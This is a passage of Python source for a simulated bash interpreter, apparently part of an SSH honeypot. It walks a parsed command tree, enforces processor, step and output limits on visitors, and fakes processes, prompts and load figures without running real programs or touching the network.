"""Pretends to be bash.

It walks through the tree made by parse.py and calls our own Python
functions from commands.py. It never starts a program, never opens a real
file and never opens a network connection. tests/test_safety.py checks that
the code cannot even import the modules that would allow it.

Every visitor has budgets (processor time, steps, output, memory). When one
is used up, SessionOver ends that visit and nobody else notices.

A line is run piece by piece ("a; b && c" has three). Between two pieces the
door shows the answers, or opens a program that talks with the visitor, such
as an editor (apps.py), or a shell inside the shell ("sudo su", "ssh db-01").
"""
import contextlib
import re
import signal
import time

from . import kits, tiny
from .living import load
from .manners import RECENT, answer, missed
from .node import DiskError, Node
from .parse import DECLARE, Incomplete, Parser, ShellSyntax
from .patterns import escape, shape
from .tools import sort_of, start

MAX_STEPS = 12000             # commands and loop turns in one line
MAX_LOOPS = 200              # turns of one while loop
MAX_OUTPUT = 256 * 1024      # characters one line may print
MAX_TEXT = 64 * 1024         # characters in one variable
MAX_PIPE = 1024 * 1024       # characters between two commands: a whole log, or a kit in base64
MAX_FIELDS = 2000            # words after $x and * are replaced
MAX_TIME = 0.8               # seconds of processor time one line may use
AWAY, AWAY_LOOP = 7200, 45    # seconds of fake time we follow a job in the background, and a loop in it (a watchdog)
LOOKS = 1024 * 1024          # letters of one visit that we search for clues
AWAY_STEPS, AWAY_TIME = 20000, 1.2    # its own steps and processor time, for all jobs of one line together
MAX_WAIT = 12                # seconds one line may make a program wait (sleep, wget)
BURST, REFILL = 9.0, .05     # processor time one visitor may use, and how fast it comes back


class Stays(Exception):
    """A program in the background goes on for ever, like a watchdog. The text is its name."""


class SessionOver(Exception):
    pass


class Leave(Exception):
    """The visitor typed exit."""


class HangUp(Exception):
    """The whole connection ends: a restart, or they closed their own shell."""


class LoopJump(Exception):
    def __init__(self, kind, n=1):
        self.kind, self.n = kind, n


class Back(Exception):
    """return: leave this function."""


class Abort(Exception):
    """A mistake that stops the whole line: ${x:?}, 1/0, a readonly name."""


class Map(dict):
    """declare -A: a list with words as keys. A normal list is a dict with numbers."""


class In:
    """Text waiting to be read (stdin). Loops share it line by line."""

    def __init__(self, text='', keys=False):
        self.text, self.pos = text, 0
        self.keys = keys                 # True when it is somebody's keyboard
        self.node = None                 # the file behind "< file", when we know more than its text

    def all(self):
        rest, self.pos = self.text[self.pos:], len(self.text)
        return rest

    def line(self):
        if self.pos >= len(self.text):
            return None
        end = self.text.find('\n', self.pos)
        end = len(self.text) if end < 0 else end + 1
        out, self.pos = self.text[self.pos:end], end
        return out


class Pipe:
    """Collects text inside $(...) or between two commands."""

    def __init__(self, most=MAX_TEXT):
        self.parts, self.size, self.most = [], 0, most

    def write(self, text):
        if self.size < self.most:                # what fits, not all or nothing
            self.parts.append(text[:self.most - self.size])
        self.size += len(text)

    def text(self):
        return ''.join(self.parts)


class ToFile:
    """Collects what a command prints and writes the file once, at the end."""

    def __init__(self, shell, path, append):
        self.shell, self.path, self.append = shell, path, append
        self.parts, self.size, self.more = [], 0, 0
        self.like = None                         # cat big > copy: the copy is as big as the first

    def write(self, text):
        left = MAX_OUTPUT * 2 - self.size
        if left > 0:
            self.parts.append(text[:left])
        self.size += len(text)
        if len(text) > left:                     # after that we only count
            self.more += len(text[max(0, left):].encode('utf-8', 'surrogateescape'))

    def close(self):
        text, self.parts = ''.join(self.parts), []
        if text:
            self.shell.store(self.path, text, True, how='append' if self.append else 'write')
            known = self.shell.brought
            if known and self.size == len(known[0]) > 1000 and known[0].startswith(text):
                self.shell.layer.change(self.path, size=known[1].sums.size)       # cat > file: all of it
            elif self.like and not self.append:
                self.shell.layer.change(self.path, size=self.like.size, sums=self.like.sums)
            elif self.more:
                self.shell.layer.change(self.path, size=self.shell.layer.raw(self.path).length(self.shell) + self.more)


class Screen:
    """What the visitor sees: 1 is normal text, 2 is errors."""

    def __init__(self, shell, fd):
        self.shell, self.fd = shell, fd

    def write(self, text):
        sh = self.shell
        sh.printed += len(text)
        if sh.printed > MAX_OUTPUT:
            raise SessionOver('too much output')
        sh.shown.append((self.fd, text))
        sh.when.append(sh.delay)


class Nowhere:
    def write(self, text):
        pass


class IO:
    """The three standard streams of one command. "more" has 3, 4... after exec 3>file"""

    def __init__(self, stdin, out, err, more=None):
        self.stdin, self.o, self.e, self.more = stdin, out, err, more or {}

    def out(self, text):
        self.o.write(text)

    def err(self, text):
        self.e.write(text)


class Shell:
    strict = False                   # the tests turn this on
    width, height, quiet = 0, 24, False      # the size of the screen; quiet: no greeting
    trusted = False                  # they typed the right password for sudo
    last = False                     # "ssh host command": the shell ends after this line
    called = ''                      # the name they used to come here with ssh
    simple, begun = False, ''        # simple: not a shell but a list of commands, like on a router

    def __init__(self, world, layer, user='root', event=None, tty=False, came_from=('192.0.2.1', 40022), guest=None, above=None):
        from .commands import COMMANDS, BUILTINS
        self.commands, self.builtins = COMMANDS, BUILTINS
        self.world, self.layer, self.tty, self.guest = world, layer, tty, guest
        self.visitor, self.visitor_port = came_from      # a real server shows visitors their own address
        self.ip = guest.ip if guest else came_from[0]
        self.event = event or (lambda kind, /, **data: None)
        self.vars = {'SHELL': '/bin/bash', 'PATH': world_path(), 'LANG': 'en_US.UTF-8' if world.system.name != 'Debian GNU/Linux' else 'C.UTF-8', 'SHLVL': '1', 'IFS': ' \t\n'}
        self.become(user)
        self.cwd = self.home if layer.raw(self.home) else '/'
        self.vars.update(PWD=self.cwd, SSH_CLIENT='%s %d 22' % came_from, SSH_CONNECTION='%s %d %s 22' % (*came_from, world.ip))
        if tty:
            self.vars.update(TERM='xterm-256color', SSH_TTY='/dev/pts/0')
        if not world.box and above is None:      # what the login itself adds
            self.vars.update(XDG_RUNTIME_DIR='/run/user/%d' % self.uid, XDG_SESSION_TYPE='tty', XDG_SESSION_CLASS='user', DBUS_SESSION_BUS_ADDRESS='unix:path=/run/user/%d/bus' % self.uid)
            if world.system.family == 'redhat':
                self.vars['MAIL'] = '/var/spool/mail/' + user
            elif not tty:
                self.vars['MAIL'] = '/var/mail/' + user
            else:
                self.vars.update(MOTD_SHOWN='pam', LESSOPEN='| /usr/bin/lesspipe %s', LESSCLOSE='/usr/bin/lesspipe %s %s')
        self.exported = set(self.vars) - {'IFS'}
        self.funcs, self.args, self.name, self.arrays = {}, [], '-bash' if tty and above is None else 'bash', {}
        self.aliases = self.usual_aliases() if tty else {}
        self.vars['PS1'] = self.usual_prompt()
        self.status, self.level, self.delay, self.steps, self.printed = 0, 0, 0.0, 0, 0
        self.shown, self.when = [], []
        self.history, self.old = [], None
        self.fields_used = 0
        self.normal, self.errors = Screen(self, 1), Screen(self, 2)
        self.app = self.next = None              # a program that wants the keyboard, a shell inside this one
        self.front, self.direct, self.pipe_texts, self.texts = None, False, [], {}
        layer.pids = layer.pids or world.top_pid
        self.session = 1000 + layer.pids % 7000
        if 'XDG_SESSION_TYPE' in self.vars:
            self.vars['XDG_SESSION_ID'] = str(self.session)
            self.exported.add('XDG_SESSION_ID')
        self.start_processes(above)
        self.current = self.pid
        self.traps, self.flags, self.frozen, self.sources, self.numbers, self.calls = {}, set(), set(), {}, set(), []
        self.scopes, self.given, self.stack, self.pipes = [], {}, [], []
        self.calm = self.loops = self.sourcing = 0
        self.option_at, self.kept, self.fds, self.tubes = (0, 1), None, 64, {}

    # --- who we are --------------------------------------------------------
    @property
    def users(self):
        """{name: (number, home)}: everybody in /etc/passwd at this moment."""
        return self.layer.people(self.world)[0]

    @property
    def groups(self):
        return self.layer.people(self.world)[1]

    def become(self, user):
        users = self.users
        self.uid, self.home = users.get(user, (1000, '/home/' + user))
        self.user = next((n for n, (uid, _) in users.items() if uid == self.uid), user) if user in users else user      # two names, one number: Linux shows the first
        self.gids = {g for g, _ in self.groups.get(user, [(self.uid, user)])}
        self.vars.update(HOME=self.home, USER=user, LOGNAME=user)

    def knows(self, role, user, word):
        """Is this the password of that user? The last one that somebody set is the only right one."""
        own = self.guest.passwords if self.guest else {}
        if (role, user) in own:
            return own[role, user] == word
        said = self.layer.ring.accounts.says(role, user, word, self.ip) if self.layer.ring else None
        return self.world.co.password_opens(role, user, word, self.ip) if said is None else said

    def usual_aliases(self):
        s = self.world.system
        if self.world.box or s.family == 'debian' and s.name != 'Ubuntu' and self.uid == 0:
            return {}
        if s.family == 'debian':
            return {'ll': 'ls -alF', 'la': 'ls -A', 'l': 'ls -CF', 'ls': 'ls --color=auto', 'grep': 'grep --color=auto', 'egrep': 'egrep --color=auto', 'fgrep': 'fgrep --color=auto'}
        more = {'ll': 'ls -l --color=auto', 'ls': 'ls --color=auto', 'l.': 'ls -d .* --color=auto', 'grep': 'grep --color=auto'}
        return {**more, 'rm': 'rm -i', 'cp': 'cp -i', 'mv': 'mv -i'} if self.uid == 0 else more

    def usual_prompt(self):
        s = self.world.system
        if s.family == 'redhat':
            return '[\\u@\\h \\W]\\$ '
        if s.name == 'Ubuntu' and self.uid and self.tty:
            return '\\e[01;32m\\u@\\h\\e[00m:\\e[01;34m\\w\\e[00m\\$ '
        return '\\u@\\h:\\w\\$ '

    def prompt(self):
        """PS1, the way bash shows it."""
        home, cwd = self.home, self.cwd
        short = '~' + cwd[len(home):] if cwd == home or cwd.startswith(home.rstrip('/') + '/') else cwd
        signs = {'u': self.user, 'h': self.world.host, 'H': self.world.host, 'w': short, 'W': '~' if short == '~' else cwd.rsplit('/', 1)[-1] or '/',
                 '$': '#' if self.uid == 0 else '$', 'n': '\n', 'e': '\x1b', 'a': '\a', '[': '', ']': '', 's': 'bash', 't': time.strftime('%H:%M:%S', time.gmtime(self.now()))}
        return re.sub(r'\\(033|[a-zA-Z$\[\]])', lambda m: '\x1b' if m[1] == '033' else signs.get(m[1], m[0]), self.vars.get('PS1', '\\$ ')[:300])

    # --- processes -----------------------------------------------------------
    def tick(self):
        self.layer.pids += 1 + self.world.rng.randint(0, 2)
        return self.layer.pids

    def start_processes(self, above):
        """The line of programs between the front door and this shell."""
        tty = 'pts/0' if self.tty else '?'

        def row(user, cmd, rss, stat='S', tt=tty):
            return dict(user=user, pid=self.tick(), ppid=self.chain[-1]['pid'] if self.chain else 1, cpu=0.0, mem=0.0, vsz=rss * 2 + 1200, rss=rss, tty=tt, stat=stat, cmd=cmd, t=self.now(), own=True, unit='ssh.service')
        self.chain = list(above or [])
        if above is None and not self.world.box:
            self.chain.append(row('root', 'sshd: %s [priv]' % self.user if self.uid else 'sshd: root@' + ('pts/0' if self.tty else 'notty'), 8940, 'Ss', '?'))
            if self.uid:
                self.chain.append(row(self.user, 'sshd: %s@%s' % (self.user, 'pts/0' if self.tty else 'notty'), 5912, 'S', '?'))
        self.chain.append(row(self.user, '-bash' if above is None and not self.world.box else 'bash', 5024, 'Ss' if above is None else 'S'))
        self.pid = self.chain[-1]['pid']

    def servants(self):
        """The processes of the system itself, as {pid: row}. They change only
        when the visitor kills or restarts something, so we keep the answer."""
        lay = self.layer
        key = (len(lay.dead), lay.boot, frozenset(lay.stopped), tuple(lay.again.items()))
        if lay.servants[0] == key:
            return lay.servants[1]
        rows = []
        for p in self.world.processes:
            unit = p.get('unit')
            if p['pid'] in lay.dead or unit in lay.stopped or lay.boot and p['pid'] == self.world.rival:
                continue
            if unit in lay.again:
                pid, t = lay.again[unit]
                p = {**p, 'pid': pid + p['pid'] - self.world.services[unit]['pid'], 't': t}
            elif lay.boot:
                p = {**p, 't': lay.boot}
            rows.append(p)
        lay.servants = key, {p['pid']: p for p in rows}
        return lay.servants[1]

    def visitors(self):
        """What visitors run right now: their shell, its commands, their programs,
        and what the other attackers left running (ring.py)."""
        now = time.time()
        rows = [p for p in self.layer.born if p['pid'] not in self.layer.dead and p.get('down', 0) <= now] + self.chain
        if self.layer.ring:
            rows += self.layer.ring.rows(self.layer) + self.layer.ring.shells(self.layer)
        for i, (text, pid) in enumerate(self.pipe_texts):
            if text and i != self.at:
                rows.append(self.row(pid, text))
        if self.current != self.pid:
            rows.append(self.row(self.current, self.doing))
        return rows

    def everyone(self):
        """All processes this visitor would see, as {pid: row}."""
        rows = [*self.servants().values(), *self.visitors()]
        rows.sort(key=lambda p: p['pid'])
        most, heavy = 100.0 * self.world.cores - 4, sum(p['cpu'] for p in rows if p['cpu'] > 60)
        if heavy > most:                     # two miners have to share the processors
            rows = [{**p, 'cpu': round(p['cpu'] * most / heavy, 1)} if p['cpu'] > 60 else p for p in rows]
        return {p['pid']: p for p in rows}

    def load(self):
        """The three numbers of "uptime". Every miner makes them go up."""
        rival = self.world.rival
        more = sum(min(p['cpu'], 100.0 * self.world.cores) for p in self.visitors()) / 100
        a, b, c = load(self.world, self.now(), bool(rival and rival not in self.servants()))
        return a + more, b + more * .96, c + more * .9

    def others(self):
        """[(user, terminal, address, since)] of other attackers who are here now."""
        return [(s.home.user, tty, far, s.began) for tty, far, s in self.layer.ring.others(self.layer) if s.tty] if self.layer.ring else []

    doing, at = 'bash', 0

    def row(self, pid, cmd):
        return dict(user=self.user, pid=pid, ppid=self.pid, cpu=0.0, mem=0.0, vsz=10616, rss=3284, tty='pts/0' if self.tty else '?', stat='R+' if self.tty else 'R', cmd=cmd, t=self.now(), own=True)

    def all_pids(self):
        return list(self.everyone())

    def process(self, pid):
        return next((p for p in self.visitors() if p['pid'] == pid), None) or self.servants().get(pid)

    def boot(self):
        return self.layer.boot or self.world.boot

    @property
    def sudo_lines(self):
        return self.layer.sudo

    # --- one line, from start to finish ----------------------------------
    def begin(self):
        self.shown, self.when, self.printed, self.steps, self.delay = [], [], 0, 0, 0.0
        self.fields_used, self.app, self.next, self.level = 0, None, None, 0
        self.spare = AWAY_TIME, AWAY_STEPS
        self.layer.shell = self
        self.tubes.clear()

    def pieces(self, text, stdin='', keys=False):
        """Run a line. Stops after every piece, so the door can show it."""
        self.begin()
        with self.limit():
            tree = Parser(text[:65536]).program()    # may raise Incomplete
        io, go = IO(In(stdin, keys), *(self.kept or (self.normal, self.errors, None))), True
        self.calm = self.loops = self.sourcing = 0
        self.scopes = []
        for item, op in tree[1]:
            if go:
                self.front = item if op != '&' else None
                with self.limit():
                    try:
                        self.one_of(item, op, io)
                    except LoopJump:
                        pass
                    except Back:
                        pass
                    except Abort as e:
                        self.complain(e, io)
                        yield
                        return
                    except Leave:
                        self.goodbye(io)
                        raise
                    finally:
                        self.kept = None if io.o is self.normal and io.e is self.errors else (io.o, io.e, io.more)
                        self.save_files(io)
                yield
            go = self.status == 0 if op == '&&' else self.status != 0 if op == '||' else True
        if self.last and 'EXIT' in self.traps:
            with self.limit():
                self.goodbye(io)
                self.save_files(io)
            yield

    def unfinished(self, text):
        return not finished(text)

    def wrong(self, e, once=False):
        """A line that makes no sense. once: ssh host "command"."""
        return '%s: %s\n' % ('bash: -c: line 0' if once else '-bash', e)

    def complain(self, e, io):
        io.err('%s: %s\n' % (self.prefix(), e))
        self.status = 1

    def goodbye(self, io):
        """trap "rm -f $tmp" EXIT"""
        if 'EXIT' in self.traps:
            code = self.status
            try:
                self.here(self.traps.pop('EXIT'), io)
            except Leave:
                pass
            self.status = code

    def save_files(self, io):
        """After "exec > file" everything goes to that file."""
        for sink in {id(x): x for x in (io.o, io.e, *io.more.values()) if isinstance(x, ToFile)}.values():
            sink.close()

    def run(self, text, stdin=''):
        """Run one line. Returns ([(1 or 2, text)...], seconds it would take)."""
        for _ in self.pieces(text, stdin):
            self.app = None
        return self.shown, min(self.delay, MAX_WAIT)

    def taken(self):
        """What was printed since the last time: [(fd, text, second)...]."""
        out = [(fd, text, t) for (fd, text), t in zip(self.shown, self.when)]
        wait, self.shown, self.when, self.delay = self.delay, [], [], 0.0
        return out, wait

    @contextlib.contextmanager
    def limit(self):
        purse, began = self.layer.purse, time.process_time()
        now = time.time()
        purse.spent, purse.at = max(0.0, purse.spent - (now - purse.at) * REFILL), now
        if purse.spent > BURST:
            raise SessionOver('used too much processor time')
        try:
            with time_limit():
                yield
        finally:
            purse.spent += time.process_time() - began

    def live(self, io):
        """May this command open a program that uses the keyboard?"""
        return self.tty and self.direct and io.o is self.normal

    def now(self):
        """Our clock moves during a fake sleep, so "sleep 5" looks honest."""
        return time.time() + self.delay

    def step(self, size=1):
        """One more command or loop turn. A file in a long list counts less."""
        self.steps += size
        if self.lonely:
            if self.steps > self.lonely[1]:
                raise SessionOver('too many steps')
        elif self.steps > MAX_STEPS:
            raise SessionOver('too many steps')

    # --- walking the tree ------------------------------------------------
    def walk(self, node, io):
        self.step()
        return getattr(self, 'do_' + node[0])(node, io)

    def do_list(self, node, io):
        go = True
        for item, op in node[1]:
            if go:
                self.one_of(item, op, io)
            go = self.status == 0 if op == '&&' else self.status != 0 if op == '||' else True
        return self.status

    def one_of(self, item, op, io):
        """One part of "a && b; c &". After "set -e" a part that fails ends the shell."""
        if op == '&':
            self.background(item, io)
        elif op in ('&&', '||'):
            self.test(item, io)
        else:
            self.walk(item, io)
            if self.status and 'e' in self.flags and not self.calm and not item[2]:
                raise Leave

    def test(self, node, io):
        """Something that may fail: "if a", "a && b"."""
        self.calm += 1
        try:
            return self.walk(node, io)
        finally:
            self.calm -= 1

    def background(self, item, io):
        """something &

        A dropper starts its miner in the background, after a "sleep 8m", so
        that nobody looks any more. We run it at once, with a clock of its
        own, and with its own limit: the line itself goes on when it is reached.
        """
        pid, wait, steps, rest = self.tick(), self.delay, self.steps, None
        if self.tty and self.level == 0:
            io.err('[1] %d\n' % pid)
        self.vars['!'], self.apart = str(pid), pid
        above, self.lonely, deep = self.lonely, (self.delay + AWAY, self.steps + self.spare[1], self.delay + AWAY_LOOP), (self.level, self.loops, self.calm)
        name = self.name
        if not above:
            rest, began = signal.setitimer(signal.ITIMER_PROF, max(.02, self.spare[0]))[0], time.process_time()
        try:
            self.inside(item, io)
        except (Stays, SessionOver) as e:
            if isinstance(e, SessionOver):
                if above:                    # the first one of them decides
                    raise
                self.event('limit', why='background: ' + str(e), name=self.name[:120])
                self.level, self.loops, self.calm = deep
                e = self.stays(name)
            if len(self.layer.born) < 30:
                self.layer.born.append(dict(user=self.user, pid=pid, ppid=1, cpu=0.0, mem=0.0, vsz=7240, rss=3480, tty='pts/0' if self.tty else '?', stat='S', cmd=str(e), exe='/usr/bin/bash', t=time.time(), unit='ssh.service'))
        finally:
            self.delay, self.apart, self.status, self.lonely = wait, None, 0, above
            if not above:
                self.spare = max(0, self.spare[0] - time.process_time() + began), max(20, self.spare[1] - self.steps + steps)
                self.steps = steps
                signal.setitimer(signal.ITIMER_PROF, max(.01, rest) if rest else 0)

    apart = lonely = brought = None

    def stays(self, name=None):
        name = name or self.name
        name = name if name not in ('-bash', 'bash', 'sh') else ''
        return Stays(('/bin/bash ' + name).strip()[:200])

    def do_pipe(self, node, io):
        nodes, negate, top = node[1], node[2], node is self.front
        self.front, began, self.fds = None if top else self.front, self.delay, self.fds if self.level else 64
        if len(nodes) > 1:
            codes = []
            before = self.pipe_texts, self.at
            self.pipe_texts = [(self.plain(n), self.tick()) for n in nodes]
            stdin = io.stdin
            for i, n in enumerate(nodes[:-1]):
                pipe, self.at, self.direct = Pipe(MAX_PIPE), i, False
                self.inside(n, IO(stdin, pipe, io.e, io.more))
                codes.append(self.status)
                stdin = In(pipe.text())
            self.at, self.direct = len(nodes) - 1, top
            self.inside(nodes[-1], IO(stdin, io.o, io.e, io.more))
            self.pipe_texts, self.at = before
            self.pipes = codes + [self.status]
            if 'pipefail' in self.flags:
                self.status = next((c for c in reversed(self.pipes) if c), 0)
        else:
            self.direct = top
            self.walk(nodes[0], io)
            self.pipes = [self.status or 0]
        self.direct = False
        if node[3]:
            t = self.delay - began + .001 + len(nodes) * .001
            io.err('real %.2f\nuser 0.00\nsys 0.00\n' % t if node[3] == '-p' else '\nreal\t%dm%.3fs\nuser\t0m0.00%ds\nsys\t0m0.00%ds\n' % (t // 60, t % 60, self.world.rng.randint(0, 2), self.world.rng.randint(0, 1)))
        if negate:
            self.status = 0 if self.status else 1
        return self.status

    def plain(self, node):
        """The text "ps" shows for the other commands of a pipe."""
        if node[0] != 'cmd' or not node[2] or any(p[0] != 'lit' for w in node[2] for p in w):
            return ''
        words = [''.join(p[1] for p in w) for w in node[2]]
        words[:1] = self.aliases.get(words[0], words[0]).split()
        return '' if not words or words[0] in self.builtins and words[0] not in self.commands else ' '.join(words)[:300]

    def inside(self, node, io):
        """A part of a pipe or $(...): changes to variables stay inside."""
        self.level += 1
        if self.level > 40:
            raise SessionOver('too deep')
        copy = lambda many: {k: type(v)(v) for k, v in many.items()} if many else {}
        saved = self.cwd, dict(self.vars), self.args, copy(self.arrays), set(self.flags), self.scopes, self.traps, self.kept
        self.scopes, self.traps = [dict(s) for s in self.scopes], {}
        io = IO(io.stdin, io.o, io.e, dict(io.more))
        try:
            return self.walk(node, io)
        except Leave:
            self.goodbye(io)
            return self.status
        except Abort as e:
            self.complain(e, io)
            return 1
        finally:
            self.cwd, self.vars, self.args, self.arrays, self.flags, self.scopes, self.traps, self.kept = saved
            self.level -= 1

    def within(self, redirects, io, work):
        """Do some work with its files opened, and close them afterwards."""
        if not redirects:
            return work(io)
        try:
            inner = self.redirected(redirects, io)
        except DiskError as e:
            io.err('%s: %s\n' % (self.prefix(), e))
            self.status = 1
            return 1
        try:
            return work(inner)
        finally:
            for sink in dict.fromkeys(inner.files):
                try:
                    sink.close()
                except DiskError as e:
                    io.err('%s: %s\n' % (self.prefix(), e))
                    self.status = 1

    def do_group(self, node, io):
        return self.within(node[2], io, lambda io: self.walk(node[1], io))

    def do_fork(self, node, io):
        return self.within(node[2], io, lambda io: self.inside(node[1], io))

    def do_if(self, node, io):
        return self.within(node[3], io, lambda io: self.really_if(node, io))

    def really_if(self, node, io):
        for test, body in node[1]:
            if self.test(test, io) == 0:
                return self.walk(body, io)
        self.status = 0
        return self.walk(node[2], io) if node[2] else 0

    def do_for(self, node, io):
        return self.within(node[4], io, lambda io: self.really_for(node, io))

    def really_for(self, node, io):
        items, self.status = self.fields(node[2]), 0
        for value in items:
            self.put(node[1], value)
            if self.turn(node[3], io):
                break
        return self.status

    def do_loop(self, node, io):
        """for ((i=0; i<3; i++))"""
        def work(io):
            first, test, step = node[1]
            self.sum(first)
            self.status = 0
            for _ in range(MAX_LOOPS * 5 if not self.lonely else MAX_LOOPS * 2):
                if test and ''.join(self.part(p) for p in test).strip() and not self.sum(test) or self.turn(node[2], io):
                    return self.status
                self.sum(step)
            raise self.stays() if self.lonely else SessionOver('endless loop')
        return self.within(node[3], io, work)

    def do_cond(self, node, io):
        from .own import Condition
        def work(io):
            c = Condition(self, node[1])
            ok = c.either()
            if c.at < len(c.words):
                raise Abort('syntax error in conditional expression')
            self.status = 0 if ok else 1
            return self.status
        return self.within(node[2], io, work)

    def do_case(self, node, io):
        def work(io):
            value = self.one(node[1])
            self.status = 0
            for patterns, body in node[2]:
                if any(shape(self.pattern(p)).fullmatch(value[:4096]) for p in patterns):
                    return self.walk(body, io)
            return 0
        return self.within(node[3], io, work)

    def pattern(self, word):
        return ''.join(escape(self.part(p)) if p[-1] else self.part(p) for p in word)[:400]

    def do_count(self, node, io):
        """(( i++ ))"""
        def work(io):
            self.status = 0 if self.sum(node[1]) else 1
            return self.status
        return self.within(node[2], io, work)

    def sum(self, word):
        from .sums import Sum, Wrong
        try:
            return Sum(''.join(self.part(p) for p in word), self).run()
        except Wrong as e:
            raise Abort(str(e)) from None


    def do_while(self, node, io):
        return self.within(node[4], io, lambda io: self.really_while(node, io))

    def really_while(self, node, io):
        last = 0
        for _ in range(MAX_LOOPS):
            if (self.test(node[1], io) == 0) == node[3]:
                self.status = last
                return last
            if self.turn(node[2], io):
                return self.status
            last = self.status
        raise self.stays() if self.lonely else SessionOver('endless loop')

    def turn(self, body, io):
        self.loops += 1
        try:
            self.walk(body, io)
        except LoopJump as j:
            self.status = 0
            if j.n > 1:
                j.n -= 1
                raise
            return j.kind == 'break'
        finally:
            self.loops -= 1
        return False

    def do_func(self, node, io):
        self.funcs[node[1]] = node[2]
        self.sources[node[1]] = '%s () \n%s' % (node[1], node[3][:2000])
        self.status = 0
        return 0

    def do_cmd(self, node, io):
        _, assigns, words, redirects = node
        keep = io
        direct, self.direct = self.direct, False

        def work(io):
            if words and words[0] and words[0][0][:2] == ('lit', 'exec') and len(words) == 1 and redirects:
                keep.o, keep.e, keep.stdin, keep.more = io.o, io.e, io.stdin, io.more     # exec > file: from now on
                self.status = 0
                return 0
            if words and len(words[0]) == 1 and words[0][0][0] == 'lit' and words[0][0][1] in DECLARE:
                args = []
                for w in words:
                    if w[0][0] == 'array':
                        self.given[w[0][1].rstrip('+')] = self.fields(w[0][2])
                        args.append(w[0][1])
                    elif w[0][0] == 'lit' and re.match(r'[A-Za-z_]\w*\+?=', w[0][1]):
                        args.append(self.one(w))
                    else:
                        args += self.split(w)
            elif words and self.aliases and len(words[0]) == 1 and words[0][0][0] == 'lit' and not words[0][0][2] and words[0][0][1] in self.aliases:
                args = self.aliases[words[0][0][1]].split() + self.fields(words[1:])
            else:
                args = self.fields(words)
            saved = {name: (self.vars.get(name), self.arrays.get(name)) for (name, _, _), _ in assigns} if args else {}
            for (name, sub, plus), word in assigns:
                value = self.fields(word[0][1]) if word and word[0][0] == 'many' else self.one(word)
                self.put(name + ('[%s]' % ''.join(self.part(p) for p in sub) if sub is not None else '') + plus, value)
                if 'x' in self.flags:
                    io.err('+ %s%s=%s\n' % (name, plus, value if isinstance(value, str) else '(%s)' % ' '.join(value)))
            if not args:
                self.status = self.status if any(p[0] == 'sub' for _, w in assigns for p in w) else 0
                return self.status
            if 'x' in self.flags:
                from .commands import quote
                io.err('+ %s\n' % ' '.join(map(quote, args)))
            self.direct = direct
            exported, self.exported = self.exported, self.exported | set(saved) if saved else self.exported
            try:
                self.status = self.call(args, io) or 0
            finally:
                self.direct = False
                if saved:
                    self.exported = exported
                    self.restore(saved)
            return self.status
        return self.within(redirects, io, work)

    # --- names ------------------------------------------------------------
    def put(self, name, value):
        """x=1, x+=1, a[2]=x, a=(1 2). "value" is a text or a list of texts."""
        plus = name.endswith('+')
        name, _, sub = name.rstrip('+').partition('[')
        sub, many = sub.rstrip(']'), self.arrays.get(name)
        if name in self.frozen:
            raise Abort('%s: readonly variable' % name)
        if isinstance(value, list):
            new = type(many)() if many is not None else {}
            if plus:
                new.update(many if many is not None else {0: self.vars[name]} if name in self.vars else {})
            for v in value:
                m = re.fullmatch(r'\[([^\]]*)\]=(.*)', v, re.S)
                new[self.key(new, m[1]) if m else max([k for k in new if isinstance(k, int)], default=-1) + 1] = m[2] if m else v
            self.arrays[name] = new
            self.vars.pop(name, None)
            return
        if sub or many is not None:
            if many is None:
                many = self.arrays[name] = {0: self.vars.pop(name)} if name in self.vars else {}
            key = self.key(many, sub or '0')
            many[key] = self.short((many.get(key, '') if plus else '') + value)
            if len(many) > MAX_FIELDS:
                raise SessionOver('too many words')
            return
        if name in self.numbers:                 # declare -i
            value, plus = str(self.sum([('lit', '(%s)+(%s)' % (self.vars.get(name) or 0, value) if plus else value, True)])), False
        self.vars[name] = self.short((self.vars.get(name, '') if plus else '') + value)

    def key(self, many, text):
        if isinstance(many, Map):
            return text.strip('"\'')
        n = self.sum([('lit', text, True)])
        return n if n >= 0 else max(many, default=-1) + 1 + n

    def keys(self, name):
        many = self.arrays.get(name)
        return ([0] if name in self.vars else []) if many is None else list(many) if isinstance(many, Map) else sorted(many)

    def many(self, name):
        if name == 'PIPESTATUS':
            return [str(c) for c in self.pipes]
        return [self.arrays[name][k] for k in self.keys(name)] if name in self.arrays else [self.vars[name]] if name in self.vars else []

    def get(self, name):                         # sums.py asks for names here
        return self.value(name)

    def remember(self, name):
        """local x: the old x comes back after the function."""
        if name not in self.scopes[-1]:
            self.scopes[-1][name] = self.vars.pop(name, None), self.arrays.pop(name, None)

    def restore(self, saved):
        for name, (text, many) in saved.items():
            for pool, old in ((self.vars, text), (self.arrays, many)):
                pool.pop(name, None) if old is None else pool.__setitem__(name, old)

    def cut(self, text, most=-1):
        """Split a text at the signs in IFS, at most so many times."""
        ifs = self.vars.get('IFS', ' \t\n')
        white, hard = [re.escape(''.join(c for c in ifs if (c in ' \t\n') == w)) for w in (True, False)]
        if not ifs or not text:
            return [text] if text else []
        text = text.strip(''.join(c for c in ifs if c in ' \t\n')) if white else text
        rx = re.compile('|'.join(x for x in ('[%s]*[%s][%s]*' % (white, hard, white) if hard and white else '[%s]' % hard if hard else '', '[%s]+' % white if white else '') if x))
        bits = rx.split(text, maxsplit=max(0, most)) if most else [text]
        return bits[:-1] if hard and bits[-1] == '' and most < 0 else bits if text else []

    # --- calling a command -----------------------------------------------
    def prefix(self):
        if self.name in ('sh', 'dash') and self.world.system.family == 'debian':
            return self.name + ': 1'
        if self.world.system.family == 'busybox':
            return self.name if self.name == 'sh' and self.tty and not self.level else self.name + ': line 1'
        if self.name in ('bash', '-bash', 'sh'):
            return self.name + ': line 1' if (self.level or not self.tty) and self.world.system.bash >= '5.1' else self.name
        return self.name + ': line 1'

    def call(self, args, io):
        self.step()
        name = args[0]
        if name in self.funcs:
            saved, self.args = self.args, args[1:]
            self.level += 1
            if self.level > 40:
                raise SessionOver('too deep')
            self.scopes.append({})
            self.calls.append(name)
            loops, self.loops = self.loops, 0
            try:
                return self.walk(self.funcs[name], io)
            except Back:
                return self.status
            finally:
                self.args, self.level, self.loops = saved, self.level - 1, loops
                self.restore(self.scopes.pop())
                self.calls.pop()
        if name in self.builtins:
            return self.guard(self.builtins[name], args, io)
        before = self.current, self.doing
        self.current, self.doing = self.tick(), ' '.join(args)[:400]
        try:
            return self.start(name, args, io)
        finally:
            if not (self.app or self.next):                  # it ended: nobody may find it in /proc now
                self.current, self.doing = before

    def start(self, name, args, io):
        path = self.find(name)
        node = self.layer.get(path) if path else None
        if node is None:
            self.event('unknown', name=name[:80])
            from .packages import hint
